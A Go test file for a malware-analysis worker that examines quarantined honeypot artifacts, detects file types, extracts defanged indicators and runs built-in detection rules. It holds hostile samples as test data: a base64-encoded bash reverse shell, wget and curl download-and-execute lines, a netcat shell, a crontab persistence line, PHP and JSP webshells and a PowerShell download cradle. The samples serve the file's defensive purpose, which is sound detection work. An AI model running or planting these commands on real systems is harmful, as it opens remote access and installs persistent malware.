package analysis

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/textscan"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func builtinRules(t *testing.T) *Rules {
	t.Helper()
	rules, err := LoadRules("")
	require.NoError(t, err)
	return rules
}

func TestDetectType(t *testing.T) {
	for name, tc := range map[string]struct{ data, kind, script string }{
		"empty":             {"", "empty", ""},
		"text":              {"hello world, just text\n", "text", ""},
		"binary":            {"\x01\x02\x03\xff\xfe", "data", ""},
		"gzip":              {"\x1f\x8b\x08\x00", "gzip", ""},
		"zip":               {"PK\x03\x04rest", "zip", ""},
		"dos":               {"MZ and nothing else", "dos", ""},
		"java":              {"\xca\xfe\xba\xbe\x00\x00\x00\x34", "java-class", ""},
		"shebang":           {"#!/usr/bin/env python3\nprint(1)\n", "script", scriptPython},
		"shell shebang":     {"#!/bin/sh\nid\n", "script", scriptShell},
		"shell":             {"cd /tmp; wget http://a.example/x; chmod 777 x; ./x > /dev/null\n", "script", scriptShell},
		"python":            {"import os\ndef main():\n    os.system('id')\n", "script", scriptPython},
		"perl":              {"use strict;\nmy $x = 1;\n", "script", scriptPerl},
		"powershell":        {"$c = New-Object Net.WebClient\n$c.DownloadString('x') | iex\n", "script", scriptPowerShell},
		"php in an image":   {"GIF89a<?php echo 1; ?>", "gif", scriptPHP},
		"one word is plain": {"please use curl to test this\n", "text", ""},
	} {
		t.Run(name, func(t *testing.T) {
			got := detectType([]byte(tc.data))
			assert.Equal(t, tc.kind, got.Type)
			assert.Equal(t, tc.script, got.Script)
		})
	}
}

func TestEntropy(t *testing.T) {
	assert.Zero(t, entropy(nil))
	assert.Zero(t, entropy([]byte("aaaa")))
	assert.Equal(t, 1.0, entropy([]byte("abab")))
	all := make([]byte, 256)
	for i := range all {
		all[i] = byte(i)
	}
	assert.Equal(t, 8.0, entropy(all))
}

func TestAnalyze_Script(t *testing.T) {
	hidden := base64.StdEncoding.EncodeToString([]byte("bash -i >& /dev/tcp/198.51.100.8/4444 0>&1"))
	data := []byte("#!/bin/sh\nwget http://198.51.100.9/a.sh -O a\nchmod +x a\necho " + hidden + " | base64 -d | sh\n")
	report := &Report{}
	analyze(t.Context(), data, builtinRules(t), report)

	assert.Equal(t, StatusComplete, report.Status)
	assert.Empty(t, report.Errors)
	assert.Equal(t, scriptShell, report.FileType.Script)
	assert.Contains(t, report.IOCs, textscan.IOC{Type: textscan.KindURL, Value: "hxxp://198[.]51[.]100[.]9/a.sh"})
	assert.Contains(t, report.IOCs, textscan.IOC{Type: textscan.KindIP, Value: "198[.]51[.]100[.]8"}, "from the decoded layer")
	assert.NotContains(t, report.Excerpt, "http://")
	assert.NotContains(t, strings.Join(report.Strings, "\n"), "http://")
	require.NotEmpty(t, report.Layers)
	assert.Equal(t, "base64", report.Layers[0].Encoding)

	matched := map[string]int{}
	for _, rule := range report.Rules {
		matched[rule.Name] = rule.Layer
		assert.Equal(t, builtinSource, rule.Source)
	}
	assert.Equal(t, map[string]int{"shell_download_and_execute": 0, "reverse_shell": 1}, matched)
}

func TestAnalyze_LimitsTheReport(t *testing.T) {
	var data strings.Builder
	for i := range 1000 {
		fmt.Fprintf(&data, "\x00\x01http://host-%d.example/%s\x00", i, strings.Repeat("x", 400))
	}
	report := &Report{}
	analyze(t.Context(), []byte(data.String()), builtinRules(t), report)
	assert.Len(t, report.Strings, maxReportedStrings)
	assert.True(t, report.StringsTruncated)
	assert.Len(t, report.IOCs, maxReportedIOCs)
	for _, s := range report.Strings {
		assert.LessOrEqual(t, len(s), maxReportedStringBytes)
	}
}

func TestAnalyze_OutOfTime(t *testing.T) {
	ctx, cancel := context.WithCancel(t.Context())
	cancel()
	report := &Report{}
	analyze(ctx, []byte("data"), builtinRules(t), report)
	assert.Equal(t, StatusPartial, report.Status)
	assert.NotEmpty(t, report.Errors)
}

func TestStarterRules(t *testing.T) {
	rules := builtinRules(t)
	assert.Equal(t, 8, rules.Len())
	packed, _ := syntheticELF(t, "UPX!")
	for name, sample := range map[string]string{
		"generic_coin_miner":         `{"url": "STRATUM+tcp://pool.example:3333"}`,
		"generic_flood_bot":          "/bin/busybox and /dev/watchdog",
		"php_webshell_eval":          "<?php @eval($_POST['x']); ?>",
		"jsp_webshell":               `<% Runtime.getRuntime().exec(request.getParameter("c")); %>`,
		"shell_download_and_execute": "curl -s http://a.example/x | bash",
		"shell_persistence":          "echo '* * * * * x' | crontab -",
		"reverse_shell":              "nc 198.51.100.1 4444 -e /bin/sh",
		"upx_packed":                 string(packed),
	} {
		t.Run(name, func(t *testing.T) {
			matches, err := rules.scan(t.Context(), []byte(sample))
			require.NoError(t, err)
			require.Len(t, matches, 1)
			assert.Equal(t, name, matches[0].Name)
			assert.NotEmpty(t, matches[0].Description)
			assert.Contains(t, []string{"low", "medium", "high"}, matches[0].Severity)
			assert.NotEmpty(t, matches[0].Strings)
		})
	}
	matches, err := rules.scan(t.Context(), []byte("a plain note about curl, eval and busybox\n"))
	require.NoError(t, err)
	assert.Empty(t, matches)
}

func rulesDir(t *testing.T, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	for name, text := range files {
		require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(text), 0o600))
	}
	return dir
}

func TestLoadRules_Directory(t *testing.T) {
	rules, err := LoadRules(rulesDir(t, map[string]string{
		"own.yar":    `rule own { meta: description = "mine" strings: $a = "synthetic-marker" condition: $a }`,
		"readme.txt": "not a rule",
	}))
	require.NoError(t, err)
	assert.Equal(t, 9, rules.Len())
	matches, err := rules.scan(t.Context(), []byte("xx synthetic-marker xx"))
	require.NoError(t, err)
	assert.Equal(t, []RuleMatch{{Name: "own", Source: "own.yar", Description: "mine", Strings: []string{"$a"}}}, matches)

	_, err = LoadRules(filepath.Join(t.TempDir(), "none"))
	assert.Error(t, err)
}

// A rule that would silently never match must not load.
func TestLoadRules_RejectsUnsupportedRules(t *testing.T) {
	for name, text := range map[string]string{
		"syntax error":       `rule broken {`,
		"count of them":      `rule r { strings: $a = "aaaa" $b = "bbbb" condition: 2 of them }`,
		"string count":       `rule r { strings: $a = "aaaa" condition: #a > 2 }`,
		"undefined string":   `rule r { strings: $a = "aaaa" condition: $b }`,
		"unknown set":        `rule r { strings: $a = "aaaa" condition: any of ($x_*) }`,
		"them without any":   `rule r { condition: any of them }`,
		"unknown function":   `rule r { strings: $a = "aaaa" condition: $a and int99(0) == 1 }`,
		"unknown modifier":   `rule r { strings: $a = "aaaa" wide condition: $a }`,
		"no fixed bytes":     `rule r { strings: $a = /[a-z]+/ condition: $a }`,
		"defined twice":`rule upx_packed { strings: $a = "aaaa" condition: $a }`,
		"long expression":    `rule r { strings: $a = /abcd` + strings.Repeat("x", maxPatternBytes) + `/ condition: $a }`,
		"backtracking regex": `rule r { strings: $a = /abcd(?=efgh)/ condition: $a }`,
	} {
		t.Run(name, func(t *testing.T) {
			_, err := LoadRules(rulesDir(t, map[string]string{"r.yar": text}))
			assert.Error(t, err)
		})
	}
	_, err := LoadRules(rulesDir(t, map[string]string{"big.yar": strings.Repeat(" ", maxRuleFileBytes+1)}))
	assert.ErrorContains(t, err, "larger than")
}

// Worker

type fixture struct {
	config Config
}

func newFixture(t *testing.T) fixture {
	t.Helper()
	root := t.TempDir()
	quarantine := filepath.Join(root, "quarantine")
	require.NoError(t, os.Mkdir(quarantine, 0o700))
	return fixture{Config{
		Quarantine: quarantine, Reports: filepath.Join(root, "reports"), Interval: time.Millisecond,
		Timeout: time.Minute, MaxBytes: DefaultMaxBytes, Rules: builtinRules(t),
	}}
}

func hashOf(content string) string {
	hash := sha256.Sum256([]byte(content))
	return hex.EncodeToString(hash[:])
}

// write stores a file like the quarantine does: under a temporary name, then
// renamed, so that a running worker never sees half of it.
func (f fixture) write(t *testing.T, name, content string) {
	t.Helper()
	temp := filepath.Join(f.config.Quarantine, tempPrefix+name)
	require.NoError(t, os.WriteFile(temp, []byte(content), 0o400))
	require.NoError(t, os.Rename(temp, filepath.Join(f.config.Quarantine, name)))
}

// add stores an artifact and then its metadata, which must come last.
func (f fixture) add(t *testing.T, name, content, metadata string) {
	t.Helper()
	f.write(t, name, content)
	if metadata != "" {
		f.write(t, name+".json", metadata)
	}
}

func (f fixture) addValid(t *testing.T, content string) string {
	t.Helper()
	name := hashOf(content)
	f.add(t, name, content, fmt.Sprintf(`{"schemaVersion":1,"sha256":%q,"md5":"0123","mimeType":"text/plain","truncated":true,"observations":[{"source":"ssh_command"}]}`, name))
	return name
}

func (f fixture) run(t *testing.T) int {
	t.Helper()
	worker, err := NewWorker(f.config)
	require.NoError(t, err)
	defer worker.Close()
	written, err := worker.RunOnce(t.Context())
	require.NoError(t, err)
	return written
}

func (f fixture) reports(t *testing.T) *Reports {
	t.Helper()
	reports, err := OpenReports(f.config.Reports)
	require.NoError(t, err)
	t.Cleanup(func() { reports.Close() })
	return reports
}

func TestWorker_WritesOneReportPerArtifact(t *testing.T) {
	f := newFixture(t)
	name := f.addValid(t, "#!/bin/sh\necho synthetic\n")
	require.NoError(t, os.WriteFile(filepath.Join(f.config.Quarantine, ".tmp-1"), []byte("half"), 0o600))
	f.add(t, hashOf("no metadata yet"), "no metadata yet", "")
	require.NoError(t, os.Chmod(f.config.Quarantine, 0o500))
	t.Cleanup(func() { _ = os.Chmod(f.config.Quarantine, 0o700) })
	before, err := os.ReadDir(f.config.Quarantine)
	require.NoError(t, err)

	assert.Equal(t, 1, f.run(t), "works on a read-only quarantine")
	assert.Equal(t, 0, f.run(t), "an artifact is analyzed once")

	after, err := os.ReadDir(f.config.Quarantine)
	require.NoError(t, err)
	assert.Len(t, after, len(before), "nothing is written to the quarantine")

	reports := f.reports(t)
	names, err := reports.List()
	require.NoError(t, err)
	assert.Equal(t, []string{name}, names)
	report, err := reports.Read(name)
	require.NoError(t, err)
	assert.Equal(t, ReportSchemaVersion, report.SchemaVersion)
	assert.Equal(t, StatusComplete, report.Status)
	assert.Equal(t, "ssh_command", report.Source)
	assert.True(t, report.Truncated)
	assert.Equal(t, report.Size, report.BytesAnalyzed)
	assert.Equal(t, scriptShell, report.FileType.Script)

	info, err := os.Stat(f.config.Reports)
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o700), info.Mode().Perm())
	files, err := os.ReadDir(f.config.Reports)
	require.NoError(t, err)
	assert.Len(t, files, 1, "no marks or temporary files are left")
}

func TestWorker_SkipsBadArtifacts(t *testing.T) {
	f := newFixture(t)
	content := "synthetic"
	name := hashOf(content)
	for i, metadata := range []string{
		`not JSON`,
		fmt.Sprintf(`{"schemaVersion":2,"sha256":%q}`, name),
		fmt.Sprintf(`{"schemaVersion":1,"sha256":%q}`, strings.Repeat("0", 64)),
	} {
		f := newFixture(t)
		f.add(t, name, content, metadata)
		assert.Zero(t, f.run(t), "metadata %d", i)
	}

	// Content that does not match its name, a missing file and a link.
	other := strings.Repeat("a", 64)
	f.add(t, other, content, fmt.Sprintf(`{"schemaVersion":1,"sha256":%q}`, other))
	missing := strings.Repeat("b", 64)
	require.NoError(t, os.WriteFile(filepath.Join(f.config.Quarantine, missing+".json"), fmt.Appendf(nil, `{"schemaVersion":1,"sha256":%q}`, missing), 0o400))
	link := strings.Repeat("c", 64)
	require.NoError(t, os.Symlink("/etc/hosts", filepath.Join(f.config.Quarantine, link)))
	require.NoError(t, os.WriteFile(filepath.Join(f.config.Quarantine, link+".json"), fmt.Appendf(nil, `{"schemaVersion":1,"sha256":%q}`, link), 0o400))
	assert.Zero(t, f.run(t))
}

func TestWorker_ReadsOnlyTheStartOfLargeArtifacts(t *testing.T) {
	f := newFixture(t)
	f.config.MaxBytes = 10
	name := f.addValid(t, "0123456789 the rest is not read")
	assert.Equal(t, 1, f.run(t))
	report, err := f.reports(t).Read(name)
	require.NoError(t, err)
	assert.Equal(t, int64(10), report.BytesAnalyzed)
	assert.Equal(t, int64(31), report.Size)
	assert.NotContains(t, report.Excerpt, "rest")
}

func TestWorker_TimeLimit(t *testing.T) {
	f := newFixture(t)
	f.config.Timeout = time.Nanosecond
	name := f.addValid(t, "synthetic")
	assert.Equal(t, 1, f.run(t))
	report, err := f.reports(t).Read(name)
	require.NoError(t, err)
	assert.Equal(t, StatusPartial, report.Status)
	assert.NotEmpty(t, report.Errors)
}

func TestWorker_DoesNotRepeatAnInterruptedAnalysis(t *testing.T) {
	f := newFixture(t)
	name := f.addValid(t, "synthetic")
	require.NoError(t, os.Mkdir(f.config.Reports, 0o700))
	for _, leftover := range []string{".running-" + name, ".tmp-left"} {
		require.NoError(t, os.WriteFile(filepath.Join(f.config.Reports, leftover), nil, 0o600))
	}
	assert.Zero(t, f.run(t))
	report, err := f.reports(t).Read(name)
	require.NoError(t, err)
	assert.Equal(t, StatusPartial, report.Status)
	files, err := os.ReadDir(f.config.Reports)
	require.NoError(t, err)
	assert.Len(t, files, 1)
}

func TestWorker_RunPicksUpNewArtifacts(t *testing.T) {
	f := newFixture(t)
	worker, err := NewWorker(f.config)
	require.NoError(t, err)
	defer worker.Close()
	ctx, cancel := context.WithCancel(t.Context())
	done := make(chan error, 1)
	go func() { done <- worker.Run(ctx) }()

	name := f.addValid(t, "synthetic")
	reports := f.reports(t)
	assert.Eventually(t, func() bool { return reports.has(name) }, 10*time.Second, time.Millisecond)
	cancel()
	assert.NoError(t, <-done)
}

// The quarantine replaces the metadata when the same content arrives again. That
// can happen at any moment, and must not make the worker give up on an artifact.
func TestWorker_RunSurvivesReplacedMetadata(t *testing.T) {
	f := newFixture(t)
	worker, err := NewWorker(f.config)
	require.NoError(t, err)
	defer worker.Close()
	ctx, cancel := context.WithCancel(t.Context())
	defer cancel()
	done := make(chan error, 1)
	go func() { done <- worker.Run(ctx) }()

	reports := f.reports(t)
	var names []string
	for i := range 20 {
		name := f.addValid(t, fmt.Sprintf("synthetic %d", i))
		names = append(names, name)
		for range 50 {
			f.write(t, name+".json", fmt.Sprintf(`{"schemaVersion":1,"sha256":%q}`, name))
		}
	}
	for _, name := range names {
		assert.Eventually(t, func() bool { return reports.has(name) }, 10*time.Second, time.Millisecond)
	}
	cancel()
	assert.NoError(t, <-done)
}

func TestNewWorker_RefusesUnsafeSetups(t *testing.T) {
	for name, change := range map[string]func(t *testing.T, c *Config){
		"reports inside the quarantine": func(_ *testing.T, c *Config) { c.Reports = filepath.Join(c.Quarantine, "sub", "reports") },
		"same directory":                func(_ *testing.T, c *Config) { c.Reports = c.Quarantine },
		"quarantine inside the reports": func(_ *testing.T, c *Config) { c.Reports = filepath.Dir(c.Quarantine) },
		"reports linked into the quarantine": func(t *testing.T, c *Config) {
			require.NoError(t, os.Symlink(c.Quarantine, c.Reports))
		},
		"readable by others": func(t *testing.T, c *Config) {
			require.NoError(t, os.Mkdir(c.Reports, 0o700))
			require.NoError(t, os.Chmod(c.Reports, 0o755))
		},
		"no report directory":   func(_ *testing.T, c *Config) { c.Reports = "" },
		"no quarantine":         func(_ *testing.T, c *Config) { c.Quarantine += "-none" },
		"no rules":              func(_ *testing.T, c *Config) { c.Rules = nil },
		"no interval":           func(_ *testing.T, c *Config) { c.Interval = 0 },
		"more than the ceiling": func(_ *testing.T, c *Config) { c.MaxBytes = MaxBytesCeiling + 1 },
	} {
		t.Run(name, func(t *testing.T) {
			f := newFixture(t)
			change(t, &f.config)
			_, err := NewWorker(f.config)
			assert.Error(t, err)
			entries, err := os.ReadDir(filepath.Join(filepath.Dir(f.config.Quarantine), "quarantine"))
			require.NoError(t, err)
			assert.Empty(t, entries, "nothing is created in the quarantine")
		})
	}
}

func TestReports_Read(t *testing.T) {
	f := newFixture(t)
	require.NoError(t, os.Mkdir(f.config.Reports, 0o700))
	reports := f.reports(t)
	name := strings.Repeat("a", 64)
	write := func(content string) {
		require.NoError(t, os.WriteFile(filepath.Join(f.config.Reports, name+".json"), []byte(content), 0o600))
	}
	_, err := reports.Read("../secret")
	assert.ErrorIs(t, err, os.ErrNotExist)
	_, err = reports.Read(name)
	assert.ErrorIs(t, err, os.ErrNotExist)
	write("not JSON")
	_, err = reports.Read(name)
	assert.Error(t, err)
	write(`{"schemaVersion":99}`)
	_, err = reports.Read(name)
	assert.ErrorIs(t, err, ErrSchemaVersion)
	write(`{"schemaVersion":1,"sha256":"other"}`)
	_, err = reports.Read(name)
	assert.ErrorContains(t, err, "another artifact")
}

// The worker must be able to run without any network, and must not be able to
// reach a language model.
func TestPackageHasNoNetworkDependencies(t *testing.T) {
	output, err := exec.Command("go", "list", "-deps", ".").Output()
	require.NoError(t, err)
	dependencies := strings.Fields(string(output))
	require.Contains(t, dependencies, "github.com/harperaa/gideon/v3/internal/textscan")
	for _, forbidden := range []string{
		"net", "net/http",
		"github.com/harperaa/gideon/v3/internal/plugins",
		"github.com/harperaa/gideon/v3/internal/analyst",
	} {
		assert.NotContains(t, dependencies, forbidden)
	}
}
